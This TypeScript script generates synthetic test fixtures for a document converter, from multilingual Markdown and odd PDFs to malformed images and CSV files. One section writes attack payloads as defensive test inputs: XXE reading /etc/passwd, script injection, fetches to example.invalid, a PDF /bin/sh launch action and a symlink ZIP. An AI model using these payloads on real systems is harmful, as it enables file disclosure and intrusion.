// 어려운 경우를 모은 시험 자료(tests/fixtures/golden). 모두 합성 자료이고 실제 문서나 개인정보는 쓰지 않는다. 다시 만들 때만 돌린다: npx tsx scripts/golden.ts
import { crc32, deflateSync } from 'node:zlib';
import { mkdirSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { degrees, PDFDocument, PDFHexString, PDFName, PDFString, rgb, StandardFonts } from '@cantoo/pdf-lib';
import { zipSync } from 'fflate';
import { concat } from '@jt/engines';
import { fixture, ok, root, str } from '../tests/env.ts';

const out = path.join(root, 'tests/fixtures/golden'); mkdirSync(out, { recursive: true }); const enc = new TextEncoder(); const list: [string, string][] = []; const save = (n: string, b: Uint8Array | string, why: string) => { writeFileSync(path.join(out, n), b); list.push([n, why]); };
const chunk = (t: string, d: Buffer) => { const b = Buffer.alloc(12 + d.length); b.writeUInt32BE(d.length, 0); b.write(t, 4); d.copy(b, 8); b.writeUInt32BE(crc32(b.subarray(4, 8 + d.length)), 8 + d.length); return b; }; const SIG = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]);
const ihdr = (w: number, h: number, depth = 8, type = 6) => { const b = Buffer.alloc(13); b.writeUInt32BE(w, 0); b.writeUInt32BE(h, 4); b[8] = depth; b[9] = type; return chunk('IHDR', b); };

// ── 문서
const rich = `---
title: 복잡한 원고
author: 합성 저자
lang: ko
---

# 첫째 장 — 三つの言語 and more {#ch1}

한국어, English, 日本語가 한 문단에 섞여 있다. 조합형 ${'한글'.normalize('NFD')}, 전각 ＡＢＣ, 이모지 👩‍⚕️🇰🇷, 수학 기호 𝔸ℝ, 합자 ﬁ, 폭 없는 공백\u200b, 부드러운 하이픈\u00ad도 있다.

1. 하나
   - 가운데 **굵은 [링크](https://example.com/a?b=1&c=2)**
     1. 깊은 목록 \`code <b>\`
        - 더 깊은 목록
2. 둘

   둘째 항목의 두 번째 문단.

각주는 여러 문단일 수 있다.[^long] 또 하나.[^b]

[^long]: 첫 문단.

    둘째 문단과 \`코드\`.

[^b]: 짧은 각주 [@kim2020, p. 3].

## 표

| 왼쪽 | 가운데 | 오른쪽 |
|:-----|:------:|-------:|
| 가 \\| 나 | *기울임* | 1,234.50 |
|  | 빈칸 옆 | -7 |

: 정렬이 있는 표 {#tbl:a}

+----------+-----------------+
| 병합     | 두 줄 칸        |
|          |                 |
|          | - 목록          |
|          | - 안의 목록     |
+----------+-----------------+
| 아래     | 끝              |
+----------+-----------------+

## 수식과 코드

$$\\int_0^\\infty e^{-x^2}\\,dx = \\frac{\\sqrt{\\pi}}{2}$$

\`\`\`python
# 제목이 아님
def f(x: int) -> str:
    return "한글 <&>"  # 탭\t
\`\`\`

![설명이 있는 그림](그림.png){width=40%}

> 인용문 안의 문단
>
> > 겹친 인용

# 둘째 장

[첫째 장으로](#ch1) 돌아간다.  
강제 줄바꿈 뒤의 글.

::: {#refs}
:::
`;
save('rich.md', rich, '한·영·일 혼합, 조합형 한글, 겹친 목록, 여러 문단 각주, 격자 표, 수식, 문서 안 링크'); save('그림.png', fixture('그림.png').bytes, 'rich.md의 그림'); save('refs.bib', fixture('refs.bib').bytes, 'rich.md의 참고문헌');
save('rich.docx', (await ok('md-to-docx', [str(rich, 'md', 'rich.md'), fixture('그림.png'), fixture('refs.bib')])).files[0].bytes, 'rich.md를 Word로 만든 것'); save('rich.epub', (await ok('md-to-epub', [str(rich, 'md', 'rich.md'), fixture('그림.png')])).files[0].bytes, '전자책');
save('long.md', `# 긴 문서\n\n${Array.from({ length: 400 }, (_, i) => `## 절 ${i + 1}\n\n${`${i + 1}번째 절의 본문이다. The quick brown fox. `.repeat(6)}`).join('\n\n')}\n`, '제목 401개짜리 긴 문서');
save('broken.docx', fixture('manuscript.docx').bytes.slice(0, 20000), '중간에 잘린 Word 파일'); save('empty.docx', new Uint8Array(), '0바이트'); save('fake.docx', '이것은 Word 파일이 아니다', '확장자만 Word');

// ── PDF
const page = (d: PDFDocument, w: number, h: number, t: string, rot = 0) => { const p = d.addPage([w, h]); p.drawText(t, { x: 40, y: h - 60, size: 18, color: rgb(0, 0, 0) }); if (rot) p.setRotation(degrees(rot)); return p; };
{ const d = await PDFDocument.create(); await d.embedFont(StandardFonts.Helvetica); page(d, 595, 842, 'A4 portrait'); page(d, 842, 595, 'A4 landscape'); page(d, 595, 842, 'Rotated 90', 90); page(d, 420, 595, 'A5 rotated 270', 270); const p = page(d, 612, 792, 'Letter cropped'); p.setCropBox(36, 36, 540, 720); d.setTitle('Mixed'); d.setAuthor('Synthetic'); await d.attach(enc.encode('a,b\n1,2\n'), 'data.csv', { mimeType: 'text/csv', description: 'table' }); save('mixed.pdf', await d.save(), '크기와 회전, 자른 영역이 섞이고 첨부 파일이 있는 PDF'); save('locked.pdf', (await ok('pdf-protect', [{ name: 'mixed.pdf', kind: 'pdf', bytes: await d.save() }], { user: 'open-1234', owner: 'own-1234' })).files[0].bytes, '여는 암호는 open-1234'); }
{ const d = await PDFDocument.create(); const p = page(d, 595, 842, 'Form'); const f = d.getForm(); const t = f.createTextField('name'); t.setText('Hong'); t.addToPage(p, { x: 40, y: 700, width: 200, height: 24 }); const c = f.createCheckBox('agree'); c.addToPage(p, { x: 40, y: 650, width: 16, height: 16 }); c.check(); p.node.set(PDFName.of('Annots'), d.context.obj([...(p.node.Annots()?.asArray() ?? []), d.context.register(d.context.obj({ Type: 'Annot', Subtype: 'Link', Rect: [40, 600, 200, 620], Border: [0, 0, 0], A: { S: 'URI', URI: PDFString.of('https://example.com') } }))])); page(d, 595, 842, 'Second'); save('form.pdf', await d.save(), '글 칸, 체크 상자, 링크가 있는 양식'); }
{ const d = await PDFDocument.create(); const p = page(d, 595, 842, 'Signed (simulated)'); const sig = d.context.register(d.context.obj({ Type: 'Sig', Filter: 'Adobe.PPKLite', SubFilter: 'adbe.pkcs7.detached', ByteRange: [0, 10, 20, 10], Contents: PDFHexString.of('00'.repeat(64)) })); const w = d.context.register(d.context.obj({ Type: 'Annot', Subtype: 'Widget', FT: 'Sig', T: PDFString.of('Signature1'), V: sig, Rect: [0, 0, 0, 0], P: p.ref })); p.node.set(PDFName.of('Annots'), d.context.obj([w])); d.catalog.set(PDFName.of('AcroForm'), d.context.obj({ SigFlags: 3, Fields: [w] })); save('signed.pdf', await d.save(), '서명 칸이 있는 PDF(가짜 서명)'); }
save('truncated.pdf', fixture('manuscript.pdf').bytes.slice(0, 40000), '중간에 잘린 PDF');

// ── 사진: EXIF 방향 1~8
const jpg = fixture('photo-gps.jpg').bytes; { const base = (await ok('image-exif', [fixture('photo-gps.jpg')], { action: 'remove' })).files[0].bytes; void jpg; for (const o of [3, 6, 8, 5]) { const t = Buffer.alloc(26); t.write('MM', 0); t.writeUInt16BE(42, 2); t.writeUInt32BE(8, 4); t.writeUInt16BE(1, 8); t.writeUInt16BE(0x0112, 10); t.writeUInt16BE(3, 12); t.writeUInt32BE(1, 14); t.writeUInt16BE(o, 18); const a = Buffer.concat([Buffer.from([0xff, 0xe1, 0, 0]), Buffer.from('Exif\0\0', 'latin1'), t]); a.writeUInt16BE(a.length - 2, 2); save(`orient-${o}.jpg`, concat(base.subarray(0, 2), a, base.subarray(2)), `EXIF 방향 ${o}`); } }
{ const f = (v: number[], delay: number) => Buffer.concat([Buffer.from([0x21, 0xf9, 4, 0, delay, 0, 0, 0, 0x2c, 0, 0, 0, 0, 2, 0, 2, 0, 0, 2, 3]), Buffer.from(v), Buffer.from([0])]); save('animated.gif', Buffer.concat([Buffer.from('GIF89a', 'latin1'), Buffer.from([2, 0, 2, 0, 0x80, 0, 0, 255, 0, 0, 0, 0, 255]), Buffer.from([0x21, 0xff, 11]), Buffer.from('NETSCAPE2.0', 'latin1'), Buffer.from([3, 1, 0, 0, 0]), f([0x04, 0x52, 0x00], 20), f([0x4c, 0x52, 0x00], 20), Buffer.from([0x3b])]), '움직이는 GIF 2장'); }
{ const w = 64, h = 64; const raw = Buffer.alloc(h * (1 + w * 8)); for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) { const o = y * (1 + w * 8) + 1 + x * 8; raw.writeUInt16BE(x * 1024, o); raw.writeUInt16BE(y * 1024, o + 2); raw.writeUInt16BE(30000, o + 4); raw.writeUInt16BE(65535 - x * 512, o + 6); } save('deep16.png', Buffer.concat([SIG, ihdr(w, h, 16, 6), chunk('IDAT', deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]), '16비트 투명 PNG'); }
save('huge-claim.png', Buffer.concat([SIG, ihdr(60000, 60000), chunk('IDAT', deflateSync(Buffer.alloc(1000))), chunk('IEND', Buffer.alloc(0))]), '36억 화소라고 주장하는 작은 PNG'); save('truncated.png', fixture('photo.png').bytes.slice(0, 90000), '중간에 잘린 PNG'); save('damaged.jpg', concat(jpg.subarray(0, 300), new Uint8Array(400)), '머리만 있는 JPEG');

// ── 표와 자료
save('utf16le.csv', Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('이름,번호\r\n가영,007\r\n', 'utf16le')]), 'UTF-16 LE'); save('utf16be.csv', Buffer.concat([Buffer.from([0xfe, 0xff]), Buffer.from('이름,번호\r\n가영,007\r\n', 'utf16le').swap16()]), 'UTF-16 BE');
save('tricky.csv', 'id;값;날짜;메모\r\n0012;1234567890123456789;2024-01-02;"줄이\r\n바뀐 ""따옴표"" ; 칸"\r\n0013;1e5;1/2;=1+1\r\n0014;;;TRUE\r\n', '쌍반점 구분, 앞자리 0, 긴 번호, 줄바꿈, 수식 모양'); save('ragged.csv', 'a,b,c\n1,2\n3,4,5,6\n', '칸 수가 다른 줄');
save('precise.json', '{"큰수":12345678901234567890,"소수":0.1000,"지수":1E400,"null":null,"겹침":1,"겹침":2,"깊이":[[[[]]]]}\n', '자바스크립트 숫자로 읽으면 바뀌는 값과 겹친 키');
{ const { default: X } = await import('exceljs'); const wb = new X.Workbook(); wb.created = wb.modified = new Date(0); const a = wb.addWorksheet('수식'); a.addRow(['품목', '값', '합']); a.addRow(['가', 2, { formula: 'B2*3', result: 6 }]); a.addRow(['나', new Date(Date.UTC(2024, 1, 29)), { formula: 'B3+1' }]); a.addRow(['다', null, { text: '링크', hyperlink: 'https://example.com' }]); a.mergeCells('A5:B5'); a.getCell('A5').value = '병합'; a.getCell('C5').value = { richText: [{ text: '굵' , font: { bold: true } }, { text: '게' }] }; a.getCell('B2').numFmt = '0.00'; wb.addWorksheet('빈 시트'); const c = wb.addWorksheet('숨김'); c.state = 'hidden'; c.addRow(['비밀']); save('formulas.xlsx', new Uint8Array(await wb.xlsx.writeBuffer() as ArrayBuffer), '수식, 날짜, 병합, 링크, 숨긴 시트'); }

// ── ZIP
const inner = zipSync({ 'a.txt': enc.encode('안쪽') }, { mtime: new Date(1980, 0, 1) }); const at = { mtime: new Date(1980, 0, 1) }; save('nested.zip', zipSync({ '바깥.txt': enc.encode('바깥'), '안쪽.zip': inner, '폴더/깊은/글.md': enc.encode('# 글') }, at), 'ZIP 안의 ZIP과 한글 이름');
{ const z = Buffer.from(zipSync({ 'link': enc.encode('/etc/passwd'), 'ok.txt': enc.encode('ok') }, at)); let i = z.indexOf(Buffer.from([0x50, 0x4b, 1, 2])); z.writeUInt16LE(0x031e, i + 4); z.writeUInt32LE((0o120777 << 16) >>> 0, i + 38); save('symlink.zip', z, '바깥을 가리키는 심볼릭 링크가 든 ZIP'); }

// ── 공격 흉내
save('evil.svg', '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd"><!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="20" height="20" onload="alert(1)"><script>alert(1)</script><image href="https://example.invalid/x.png" width="5" height="5"/><image xlink:href="file:///etc/passwd" width="5" height="5"/><text>&x;&b;</text><rect width="20" height="20" fill="red"/></svg>', '스크립트, 외부 그림, XXE가 든 SVG');
save('evil.html', '<!doctype html><title>x</title><base href="https://example.invalid/"><meta http-equiv="refresh" content="0;url=https://example.invalid/"><h1 onclick="alert(1)">제목</h1><script>fetch("https://example.invalid/")</script><img src=x onerror="alert(1)"><a href="javascript:alert(1)">링크</a><iframe src="https://example.invalid/"></iframe><form action="https://example.invalid/"><input name=q></form><style>@import url(https://example.invalid/a.css);body{background:url(https://example.invalid/b.png)}</style><svg><use href="https://example.invalid/#a"/></svg><p style="background:url(https://example.invalid/c.png)">본문</p>', '스크립트와 외부 주소가 든 HTML');
save('evil.md', '# 제목\n\n<script>alert(1)</script>\n\n[x](javascript:alert(1)) ![](https://example.invalid/track.png) ![](file:///etc/passwd)\n\n```{.python .run}\nimport os\n```\n\n\\input{/etc/passwd}\n\n`#read("/etc/passwd")`{=typst}\n\n본문 끝\n', '스크립트, 외부 그림, 파일 읽기 시도가 든 Markdown');
{ const d = await PDFDocument.create(); const p = page(d, 300, 300, 'Active content'); d.addJavaScript('open', 'app.alert("x");this.submitForm("https://example.invalid/")'); d.catalog.set(PDFName.of('OpenAction'), d.context.obj({ S: 'URI', URI: PDFString.of('https://example.invalid/') })); p.node.set(PDFName.of('AA'), d.context.obj({ O: { S: 'Launch', F: PDFString.of('/bin/sh') } })); save('evil.pdf', await d.save(), '자바스크립트, 자동 실행, 외부 주소가 든 PDF'); }
{ const doc = '<?xml version="1.0"?><!DOCTYPE w [<!ENTITY x SYSTEM "file:///etc/passwd">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>앞 &x; 뒤</w:t></w:r></w:p></w:body></w:document>'; save('xxe.docx', zipSync({ '[Content_Types].xml': enc.encode('<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>'), '_rels/.rels': enc.encode('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>'), 'word/document.xml': enc.encode(doc) }, at), '외부 개체(XXE)를 넣은 Word 파일'); }

// ── 대화와 개인정보 흉내
save('chatgpt.json', JSON.stringify([{ title: '여행 계획', id: 'g1', create_time: 1700000000, current_node: 'b', mapping: { r: { id: 'r', parent: null, children: ['a'], message: null }, a: { id: 'a', parent: 'r', children: ['b'], message: { id: 'a', author: { role: 'user' }, create_time: 1700000001, content: { content_type: 'text', parts: ['어디 갈까'] } } }, b: { id: 'b', parent: 'a', children: [], message: { id: 'b', author: { role: 'assistant' }, create_time: 1700000002, content: { content_type: 'text', parts: ['부산은 어때요'] } } } } }]), 'ChatGPT 내보내기 모양');
save('pii.txt', '담당: 홍길동 (합성)\n연락처 010-0000-1234, sample@example.com\n주민번호 모양 900101-1000000\nkey = "sk-test-0000000000000000000000000000"\n', '개인정보 모양의 가짜 값');
writeFileSync(path.join(out, 'README.md'), `# Golden Fixture 세트\n\n어려운 경우와 공격을 흉내 낸 합성 자료다. 실제 문서, 환자 자료, 개인정보는 없다. \`npx tsx scripts/golden.ts\`로 다시 만든다.\n\n| 파일 | 담은 것 |\n| --- | --- |\n${list.map(([a, b]) => `| \`${a}\` | ${b} |`).join('\n')}\n`); console.log(list.length);
